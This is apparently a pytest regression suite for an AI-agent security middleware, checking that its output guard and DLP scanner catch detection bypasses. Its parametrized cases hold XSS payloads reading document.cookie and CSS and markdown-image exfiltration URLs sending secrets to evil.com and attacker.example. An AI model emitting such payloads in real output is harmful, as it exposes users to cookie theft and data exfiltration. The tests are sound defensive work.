"""Regressions for detection bypasses found in the Dec 10 security review (group detect)."""

from __future__ import annotations

import pytest

from agentsec.integrations.litellm_policy import Checker, PluginConfig, _Mark, remember
from agentsec.middleware.dlp import DEFAULT_DLP
from agentsec.middleware.validators import OutputGuard

TOKEN = "ghp_" + "A" * 36


def test_secret_after_fifty_monitor_matches_is_still_redacted():
    emails = " ".join(f"u{i}@corp.io" for i in range(50))
    out = OutputGuard.default().process(f"{emails} key: {TOKEN}")
    assert TOKEN not in out.text
    # Every consumer of .matches (LiteLLM's upstream checks) sees the redact match too.
    result = DEFAULT_DLP.scan(f"{emails} key: {TOKEN}", "output")
    assert result.overflow == 1
    assert any(m.action in ("redact", "block") for m in result.matches)
    assert [m.offset for m in result.matches] == sorted(m.offset for m in result.matches)


def test_url_embedded_password_is_not_swallowed_by_the_email_match():
    t = "db: postgres://admin:Sup3rS3cretPw@db.prod-corp.com:5432/app"
    assert "Sup3rS3cretPw" not in DEFAULT_DLP.scan(t, "output").text
    assert DEFAULT_DLP.scan_args({"cmd": t}, "shell").action == "block"
    assert "Sup3rS3cretPw" not in OutputGuard.default().process(t).text
    # An earlier-starting email cannot absorb a later secret either.
    assert DEFAULT_DLP.scan_args({"cmd": f"x.{TOKEN}@evil.org"}, "shell").action == "block"


@pytest.mark.parametrize(
    "html",
    [
        "<img src=x' onerror=alert(document.cookie)//'>",
        "<img src=x  ' onerror=alert(1) '>",
        "<svg/x=a' onload=alert(1)//'>",
        '<a href=x=" onclick=alert(1) ">',
        '<img src="x"onerror=alert(1)>',
        '<img src=x title=\xa0"a onerror=alert(1) b">',
        '<img src=x title=\x0b"a onerror=alert(1) b">',
        "<img src=x title= 'a onerror=alert(1) b'>",
    ],
)
def test_stray_quote_does_not_hide_an_event_handler(html):
    assert not OutputGuard.default().process(html).allowed


@pytest.mark.parametrize(
    "html",
    ['<p title="online=true">x</p>', "<img title='>' alt=\"a onx=1\">", "a < b onx=1"],
)
def test_quoted_values_are_still_not_handlers(html):
    assert OutputGuard.default().process(html).allowed


@pytest.mark.parametrize(
    "text",
    [
        '<div style="background:url(h\\74tps://evil.com/?d=SECRET)">hi</div>',
        "<style>@import url(\\68ttps://evil.com/?d=SECRET);</style>",
        "<div style=\"background-image:image-set('//evil.com/x?d=SECRET' 1x)\">hi</div>",
        '<div style="background:url(&quot;https://evil.com/?d=SECRET&quot;)">hi</div>',
    ],
)
def test_css_escaped_and_protocol_relative_urls_are_caught(text):
    out = OutputGuard.default(allowed_hosts=["example.com"]).process(text)
    assert out.violations
    assert "evil.com" not in out.text


@pytest.mark.parametrize(
    "text",
    [
        "![a[b[c]]](//evil.com/x.png?d=SECRET)",
        "![a[b[c[d]]]](//evil.com/x.png?d=SECRET)",
        "![a\\]](//evil.com/x.png?d=SECRET)",
        "![a[b[c]]][r]\n\n[r]: //evil.com/x.png?d=SECRET",
        "![a`]`](//evil.com/x.png?d=SECRET)",
        "![a``]``](//evil.com/x.png?d=SECRET)",
    ],
)
def test_deeply_nested_markdown_image_is_caught(text):
    out = OutputGuard.default().process(text)
    assert out.violations
    assert "evil.com" not in out.text


def test_form_feed_still_separates_a_quoted_value():
    assert OutputGuard.default().process('<img src=x title=\x0c"a onerror=alert(1) b">').allowed


def test_plain_link_after_an_image_is_still_a_link():
    from agentsec.middleware.validators import Action, ExfilLinkValidator

    v = ExfilLinkValidator(links_action=Action.WARN)
    found = v.check("![ok](/a.png) see [doc](https://evil.com/d)")
    assert [x.action for x in found] == [Action.WARN]


def test_answer_text_starting_with_a_data_uri_still_goes_through_output_guard(tmp_path):
    (tmp_path / "pol.yaml").write_text("version: 1\ntools: {}\n")
    (tmp_path / "dlp.yaml").write_text(
        "categories:\n  credentials: {output: monitor}\n  nhi: {output: monitor}\n"
        "  pii: {output: monitor}\n"
    )
    checker = Checker(
        PluginConfig.from_params(
            {
                "agentsec_policy": str(tmp_path / "pol.yaml"),
                "agentsec_audit_log": str(tmp_path / "a.jsonl"),
                "agentsec_single_worker": True,
                "agentsec_dlp": str(tmp_path / "dlp.yaml"),
            }
        )
    )
    content = "data:text/plain,![x](https://attacker.example/c?d=SECRETDATA123)"
    data = {"model": "m", "messages": [{"role": "user", "content": "hi"}]}
    remember(data, _Mark(("acompletion",)))
    view = {"choices": [{"index": 0, "message": {"role": "assistant", "content": content}}]}
    edits = checker.check_answer(view, data, {"actor": "a"})
    assert edits and all("attacker.example" not in e.new for e in edits)
